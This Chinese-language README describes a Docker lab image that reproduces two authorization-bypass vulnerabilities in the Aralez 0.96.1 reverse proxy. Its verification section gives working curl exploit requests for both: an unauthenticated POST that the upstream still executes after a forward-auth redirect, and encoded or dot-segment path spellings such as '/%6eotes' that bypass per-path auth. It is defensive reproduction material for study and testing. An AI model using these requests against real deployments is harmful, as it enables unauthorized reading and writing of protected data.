# Aralez 0.96.1 漏洞复现镜像（CVE-2026-162584、CVE-2026-161552）

单容器复现环境：Aralez 0.96.1 反向代理（GitHub 官方 `v.0.96.1` 静态 musl 发布二进制）+ mock 受保护上游应用
+ mock forward-auth 服务（Python 标准库）。镜像内复现两条漏洞：

- 种子 CVE-2026-162584（CWE-863）：forward-auth 校验在 auth 服务返回 301/302 重定向后，Aralez 仍把原始
  请求（含请求体）代理到受保护上游，未认证的写请求得以生效。
- 扩展候选 CVE-2026-161552（来自种子关键词 `aralez` 的 NVD / CVE.org 检索）：路由与 per-path 鉴权按
  **原始路径**匹配（不解码 percent-encoding、不折叠 dot-segment），`GET /%6eotes`、`GET /./notes` 等等价
  拼写路径命中无鉴权的公开 `/` 路由并绕过 `/notes` 的 forward-auth，取回/写入受保护数据。

## 交付物与导入

- 镜像 tar 在**交付目录之外**的外部 tar 目录（本次交付位于 base 目录下的 `docker_tar/`）；
  校验和以 `MANIFEST.json` 的 `image.tar_sha256` / `image.tar_bytes`（131448320 字节）为准，
  交付目录内不含任何 `*.tar`。
- 导入与自发现镜像名：

```bash
docker load -i *.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':0\.96\.1$' | head -1)
docker image inspect "$IMG" --format '{{.Id}}'   # 应为 MANIFEST.json 的 image.digest
```

- 镜像 digest：`sha256:a412c6d551172f914fb23875c5c22cda317447526b4b919ce989ab0637a8155e`
  （tag `aralez:0.96.1`；同一镜像另有带内部前缀的 tag，交付文档不写出该前缀）。
- 瘦身审计（`MANIFEST.json` 的 `image.slimming`）：profile `repro-rebuild`，
  before 198,769,827 字节 → after 128,958,475 字节；方法：运行时底座从 `python:3.12-slim-bookworm`
  换为 `python:3-alpine`（去掉 Debian userland，仅保留 Python 标准库运行时）。镜像内只含 Aralez 0.96.1
  官方二进制（未改动）与两个 mock 服务脚本（同一份文件在 before/after 镜像里一致）。

## 启动

```bash
docker rm -f aralez-repro 2>/dev/null
docker run -d --name aralez-repro -p 127.0.0.1::8080 "$IMG"
docker port aralez-repro 8080          # 查看宿主端口（每次重建随机分配，必须现查）
```

- 容器内监听（都绑定容器内 `127.0.0.1`，仅 8080 发布到宿主回环）：
  - `8080/tcp` —— Aralez 0.96.1 HTTP 代理（`proxy_address_http: 0.0.0.0:8080`）
  - `8081/tcp` —— mock 受保护上游应用（未发布）
  - `8082/tcp` —— mock forward-auth 服务（未发布）
- 若改用 `-P`（大写）发布端口，Docker 会绑定到宿主**所有接口**：严禁在不可信网络/公网环境这样做，
  请始终用 `-p 127.0.0.1::8080` 只绑定回环。
- 启动约 1 秒：entrypoint 先后台启动 upstream/auth 两个 Python 服务，再 `exec aralez -c /etc/aralez/main.yaml`。
  就绪判断：`curl -sS --noproxy '*' http://127.0.0.1:<宿主端口>/health` 返回 `{"status": "ok"}`。

## 路由与默认凭据（实验室值）

`upstreams.yaml` 的 `protected.local` 虚拟主机（请求需带 `Host: protected.local`）：

| 路径 | forward-auth | 说明 |
|---|---|---|
| `/` | 无 | 公开根路由（常见反代配置；也是 CVE-2026-161552 的绕过入口） |
| `/notes` | `http://127.0.0.1:8082/auth` | 受保护资源：`GET` 返回 `{"protected": true, "notes": [...]}`，`POST` 追加一条 note。未带有效凭据 → auth 返回 **302**（`Location: https://sso.example.invalid/login`）；带 `Authorization: Bearer lab-valid-token` → auth 返回 **200** 并正常代理 |
| `/notes-deny` | `http://127.0.0.1:8082/auth-deny` | auth 恒返回 **401**（对照组：Aralez 应拒绝且不触达上游） |
| `/state` | 无 | 复现专用无鉴权观察端点，返回上游收到的 POST 记录（`received`）与已写入的 `notes` |
| `DEFAULT` 的 `/` | 无 | 任意 Host 的 `/health` 等路径直通上游，便于探测就绪 |

- mock 上游与常见 Web 应用/nginx 一样，先对请求路径做归一化（percent 解码 + `.`/`..` 折叠，
  `normalize_path()`）再分发到 `/notes`、`/state` 等处理器；记录里同时给出 `path`（原始）与
  `normalized_path`。

| 项 | 值 |
|---|---|
| forward-auth 有效 token | `Authorization: Bearer lab-valid-token`（mock auth 服务返回 200 + `X-Auth-User: alice`） |
| 上游写入接口 | `POST /notes`，JSON 体 `{"text": "..."}` → 201 并追加到内存 `notes` |

`lab-valid-token` 只是 mock 服务的演示凭据，不是任何真实系统凭据。

## 一键验证

```bash
PORT=$(docker port aralez-repro 8080 | awk -F: '{print $2}')
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/health"                      # {"status": "ok"}
curl -sS --noproxy '*' -H "Host: protected.local" "http://127.0.0.1:$PORT/state"  # {"notes": [], "received": []}
# CVE-2026-162584：未认证写请求 -> 客户端收到 301 重定向，但上游已经写入
curl -sS -i --noproxy '*' -X POST -H "Host: protected.local" -H "Content-Type: application/json" \
  -d '{"text":"demo"}' "http://127.0.0.1:$PORT/notes" | head -3
curl -sS --noproxy '*' -H "Host: protected.local" "http://127.0.0.1:$PORT/state"
# CVE-2026-161552：无凭据等价拼写路径绕过 forward-auth，读到受保护的 /notes
curl -sS --noproxy '*' -H "Host: protected.local" --path-as-is "http://127.0.0.1:$PORT/?x=1" >/dev/null
curl -sS --noproxy '*' -H "Host: protected.local" --path-as-is "http://127.0.0.1:$PORT/%6eotes"  # 200 {"protected": true, ...}
```

漏洞复现（严格验证 + 自动抓包，建议全新容器）：见 `REPORT-CVE-2026-162584.md` §4 与
`REPORT-CVE-2026-161552.md` §4；核心为

```bash
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-162584.py \
  --target "http://127.0.0.1:$PORT" --cve CVE-2026-162584 \
  --capture-port "$PORT" --project . --force --update-manifest
bash /path/to/vul/kit/scripts/repro-verify.sh poc/cve-2026-161552.py \
  --target "http://127.0.0.1:$PORT" --cve CVE-2026-161552 \
  --capture-port "$PORT" --project . --force --update-manifest
```

## 扩展候选（与种子同一镜像/版本）

种子完成后按配置运行 `nvd-search.sh`（关键词 `aralez`，通道 `api+cveorg`），候选与结果见
`docs/CVE-2026-162584-nvd-candidates.md`：

- **CVE-2026-161552**：已在本镜像复现为 PASS（`poc/cve-2026-161552.py`、`REPORT-CVE-2026-161552.md`）。
- **CVE-2026-162663**：未复现 —— 它是同一夜间队列中另一条 pending 种子（rank 23，Aralez < 0.96.2），
  按本轮 worker 约束不得作为扩展候选处理（由对应 worker 负责）。

## 已知现象（不是故障）

- v0.96.1 的 forward-auth 301/302 分支固定用 `StatusCode::MOVED_PERMANENTLY`（301）作为写给客户端的响应，
  无论 auth 服务返回 301 还是 302（v0.96.2 才保留原状态码）；本镜像的 mock auth 返回 302，客户端会看到 301。
- 未配置 Aralez 的 `log` 块，故 `docker logs aralez-repro` 为空（没有访问日志）；证据以 PCAP 与上游 `/state` 为准。
- 上游在 CVE-2026-162584 分支上收到并处理写请求后，Aralez 已关闭客户端侧连接，上游回写响应时会出现
  `BrokenPipeError`；该异常被上游脚本捕获忽略，不影响观察到的写入状态。
- `/state`、`/notes-deny`、公开根 `/` 与 `DEFAULT` 主机是复现/对照专用的配置；真实部署通常只暴露受保护路由与 forward-auth。
- 状态（`notes`/`received`）保存在上游进程内存里，容器重启即清空；重复跑 PoC 时按相对增量判定。
- 两个 PoC 都在开头等待 2.5 秒、结尾等待 1.5 秒：前者让宿主机 `dumpcap` 完成初始化，后者确保最后一个包落盘
  （PoC 自身请求只有毫秒级，否则自动抓包会漏包）。
- 容器以非 root 用户 `app`（uid 10000）运行，绑定的端口都 >1024，无需特权。
- 用 curl 手工验证路径等价拼写时需加 `--path-as-is`，否则 curl 客户端会先自己折叠 `./`、`../`，看不到绕过。

## 安全声明

- 镜像内只有 mock 上游与 mock auth 服务（无真实业务数据、无真实凭据）；`lab-valid-token` 为演示值。
- 严禁把发布端口暴露到公网或不可信网络；只绑定 `127.0.0.1`，实验后 `docker rm -f aralez-repro`。
- 请勿用本镜像承载真实目标或真实凭据。

## 这个环境不展示什么（边界）

- 仅包含受影响版本 0.96.1；不含 0.96.2 修复版（两条漏洞的修复均为源码审阅：`AuthOutcome` 三态与
  `AuthOutcome::Responded`；`normalize_path()` 归一化路由，未在镜像里实测修复版）。
- 未启用 TLS 入口（`proxy_address_tls`）；只演示明文 HTTP 代理入口。
- 种子 CVE-2026-162584 只验证了 forward-auth 返回 302 一种重定向（301 走同一代码分支，未单独发 301 响应实测）。
- 上游是 mock 应用：只证明未认证请求绕过鉴权到达/写入 mock 的 `/notes`，不声称任何特定第三方应用的业务影响。
  CVE-2026-161552 的利用还依赖上游/框架对路径做归一化（本镜像 mock 显式实现；nginx、多数框架默认如此）。
- 未测试大请求体、chunked 传输、WebSocket 升级、`%2e%2e`/双斜杠/反斜杠等更多路径拼写变体。
- 未配置 Aralez 访问日志；`/state` 为复现专用观察端点，非 Aralez 功能。
- 未复现候选 CVE-2026-162663（队列另一 pending 种子）及其它 Aralez 公告。

## 目录结构与证据

- `MANIFEST.json` —— 交付契约（镜像 digest/tar/slimming、2 条 CVE 条目、nonce、pcap 校验和）
- `REPORT-CVE-2026-162584.md`（种子）、`REPORT-CVE-2026-161552.md`（扩展候选）—— 复现报告
- `poc/cve-2026-162584.py`、`poc/cve-2026-161552.py` —— 单文件 PoC（末行 `REPRO_VERDICT: PASS ...`）
- `evidence/CVE-2026-162584.pcap`、`evidence/CVE-2026-161552.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv` —— 真实抓包与索引
- `docs/CVE-2026-162584-nvd-candidates.md` —— 扩展候选检索记录（含跳过说明）

## 漏洞状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-162584 | PASS | 67 | evidence/CVE-2026-162584.pcap | poc/cve-2026-162584.py | REPORT-CVE-2026-162584.md | Aralez 0.96.1 forward-auth: 无凭据 POST /notes 仅收到 301 重定向(Location=sso)，但上游仍收到并执行了写请求：/state.received 有本次 nonce 的 POST /notes 记录，notes 从 0 增至 2；对照：有效凭据 201、auth 401 分支未触达上游 |
| CVE-2026-161552 | PASS | 103 | evidence/CVE-2026-161552.pcap | poc/cve-2026-161552.py | REPORT-CVE-2026-161552.md | Aralez 0.96.1 按原始路径匹配路由: 无凭据 GET /notes 被 301 重定向，但等价拼写 /%6eotes、/./notes、/x/../notes、/state/../notes 均返回 200 与受保护 notes；无凭据 POST /%6eotes 未被拦截(201)且上游归一为 /notes 写入 RV-74c5e8948fe5721783a2a5e5-161552-bypass-write（notes 0→1） |

总计 2 条：PASS=2 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
